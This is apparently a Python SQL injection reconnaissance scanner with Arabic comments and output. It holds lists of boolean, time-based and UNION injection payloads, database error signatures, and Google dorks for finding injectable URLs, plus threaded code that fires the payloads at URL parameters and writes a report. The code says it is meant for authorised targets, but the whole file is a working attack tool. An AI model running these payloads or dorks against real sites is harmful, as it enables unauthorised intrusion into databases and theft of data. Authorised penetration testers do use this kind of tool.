#!/usr/bin/env python3
# غزغز - SQLi Recon & Scanner
# الهدف: اكتشاف نقاط ضعف SQL Injection في أهداف ويب مصرح بها

import requests
import urllib.parse
import re
import time
import sys
from concurrent.futures import ThreadPoolExecutor, as_completed


class SQLiRecon:
    def __init__(self, timeout=10, threads=5):
        self.timeout = timeout
        self.threads = threads
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.vulnerable = []

        self.error_patterns = [
            r"SQL syntax.*MySQL",
            r"Warning.*mysql_.*",
            r"valid MySQL result",
            r"MySqlClient\.",
            r"PostgreSQL.*ERROR",
            r"Warning.*\Wpg_.*",
            r"valid PostgreSQL result",
            r"Npgsql\.",
            r"Driver.*SQL [Ss]erver",
            r"OLE DB.*SQL Server",
            r"(\W|\A)SQL Server.*Driver",
            r"Warning.*mssql_.*",
            r"(\W|\A)SQL Server.*[0-9a-fA-F]{8}",
            r"Exception.*\WSystem\.Data\.SqlClient\.",
            r"Exception.*\WSystem\.Data\.OleDb\.",
            r"Microsoft Access Driver",
            r"JET Database Engine",
            r"Access Database Engine",
            r"ORA-\d{5}",
            r"Oracle error",
            r"Warning.*\Woci_.*",
            r"Warning.*\Wora_.*",
            r"SQLite/JDBCDriver",
            r"SQLite.Exception",
            r"System.Data.SQLite.SQLiteException",
            r"Warning.*sqlite_.*",
            r"Warning.*SQLite3::",
            r"\[SQLITE_ERROR\]",
        ]

        self.boolean_payloads = [
            "' OR '1'='1",
            "' OR '1'='1' --",
            "\" OR \"1\"=\"1",
            "\" OR \"1\"=\"1\" --",
            "' OR 1=1 --",
            "' OR 1=1 #",
            "admin' --",
            "admin' #",
        ]

        self.time_payloads = [
            "' OR SLEEP(5)--",
            "' OR pg_sleep(5)--",
            "'; WAITFOR DELAY '0:0:5'--",
            "' OR BENCHMARK(1000000,MD5(1))--",
        ]

        self.error_payloads = [
            "'",
            "\"",
            "' OR 1=1",
            "1' AND 1=2 UNION SELECT 1,2,3--",
            "1' AND 1=1 UNION SELECT 1,2,3--",
        ]

        self.dorks = [
            "inurl:id=",
            "inurl:cat=",
            "inurl:page=",
            "inurl:item=",
            "inurl:product=",
            "inurl:news.php?id=",
            "inurl:gallery.php?id=",
            "inurl:article.php?id=",
            "inurl:download.php?id=",
            "inurl:view.php?id=",
        ]

    def test_parameter(self, url, param, payload):
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qs(parsed.query)
        original_value = params.get(param, [''])[0]
        params[param] = [original_value + payload]
        new_query = urllib.parse.urlencode(params, doseq=True)
        test_url = urllib.parse.urlunparse((
            parsed.scheme, parsed.netloc, parsed.path,
            parsed.params, new_query, parsed.fragment
        ))

        try:
            start = time.time()
            resp = self.session.get(test_url, timeout=self.timeout)
            elapsed = time.time() - start

            for pattern in self.error_patterns:
                if re.search(pattern, resp.text, re.IGNORECASE):
                    return {
                        'url': test_url,
                        'param': param,
                        'payload': payload,
                        'type': 'error-based',
                        'evidence': pattern,
                        'status': resp.status_code,
                        'length': len(resp.text)
                    }

            if elapsed > 4.0:
                return {
                    'url': test_url,
                    'param': param,
                    'payload': payload,
                    'type': 'time-based',
                    'evidence': f'response time {elapsed:.2f}s',
                    'status': resp.status_code,
                    'length': len(resp.text)
                }

        except requests.RequestException:
            pass
        return None

    def scan_url(self, url):
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qs(parsed.query)

        if not params:
            return None

        results = []
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = []
            for param in params:
                for payload in self.error_payloads + self.boolean_payloads[:3]:
                    futures.append(executor.submit(self.test_parameter, url, param, payload))
                for payload in self.time_payloads[:1]:
                    futures.append(executor.submit(self.test_parameter, url, param, payload))

            for future in as_completed(futures):
                res = future.result()
                if res:
                    results.append(res)
                    self.vulnerable.append(res)
        return results if results else None

    def google_dork(self, dork, pages=1):
        base = "https://www.google.com/search?q="
        encoded = urllib.parse.quote(dork)
        return f"{base}{encoded}&num=10"

    def run(self, targets):
        print(f"[+] بدء مسح {len(targets)} هدف...")
        for target in targets:
            print(f"[*] فحص: {target}")
            res = self.scan_url(target)
            if res:
                print(f"[!] تم اكتشاف ثغرة محتملة في: {target}")
                for r in res:
                    print(f"    - المعلمة: {r['param']} | النوع: {r['type']} | البلاود: {r['payload']}")
            else:
                print(f"[-] لا توجد مؤشرات واضحة في: {target}")
        return self.vulnerable

    def report(self, filename="sqli_report.txt"):
        with open(filename, 'w', encoding='utf-8') as f:
            f.write("تقرير ثغرات SQL Injection - غزغز\n")
            f.write("=" * 40 + "\n\n")
            for v in self.vulnerable:
                f.write(f"الرابط: {v['url']}\n")
                f.write(f"المعلمة: {v['param']}\n")
                f.write(f"النوع: {v['type']}\n")
                f.write(f"البلاود: {v['payload']}\n")
                f.write(f"الدليل: {v.get('evidence', 'N/A')}\n")
                f.write("-" * 40 + "\n")
        print(f"[+] تم حفظ التقرير في: {filename}")


if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("الاستخدام: python3 sqli_recon.py <الرابط1> [الرابط2] ...")
        print("مثال: python3 sqli_recon.py http://example.com/page?id=1")
        sys.exit(1)

    targets = sys.argv[1:]
    scanner = SQLiRecon()
    scanner.run(targets)
    scanner.report()